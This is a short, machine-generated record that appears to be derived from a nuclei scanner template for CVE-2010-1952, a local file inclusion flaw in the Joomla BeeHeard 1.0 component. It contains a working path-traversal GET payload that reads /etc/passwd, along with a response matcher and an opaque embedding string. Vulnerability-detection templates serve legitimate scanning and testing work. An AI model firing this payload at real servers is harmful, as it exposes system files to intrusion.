# Slot: 929eacfffe9ced50
## Domain
security/nuclei/high

## Invariant
Joomla! Component BeeHeard 1.0 - Local File Inclusion

## Context
tags: cve, cve2010, joomla, lfi, edb, cmstactics, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1952.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_beeheard&controller=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
7er9+Cf48wAE9AkBAf0YBgANAQEDCBcAAAL39v3HA/P8AAsHAvv6AAAD//fr9gb/AwIH7Pb6APoQFfgH/wTJFwMH/ejyBPUAAxwMAQsJ+gLz8/X5BxEMFwb59vEOBvIHCwb5f+sB9e0IDgHuCwQMAAnl/ur+6/f+BP0c/BAGDQ8PHAMKBvoF/vgLEgD19Pr4+w7s/gT2+g/8G/v7BgP4CAjqDiX33O4EHP38CQby/wgGHwcR/fr4E/vy+PX8Aez2/P0L/fzwAOQZCwMR6AAE+P708gkYB+IE7hAcB+v855v7Af716QUE9wMRBfH37QAT9vYU/fX0BQ7+LQ8D8w4SCOz1+/IYARgABPvmBesE9wv49wv+HBrz/PgCBRYQCPMKARf8FvrzHQTxAwf/6wD+D/gJ9/QQBfcRAQL4AAAN+q4DEQv0B/3p5wf0Bvzw+RAODx7m/g48Fe8F/Pv9AfUFGgYE/f/7AvbuEfQK++T8+gkABP8BAAQJEPb+9Av2DBHj

## Metadata
- source: marked
- severity: high
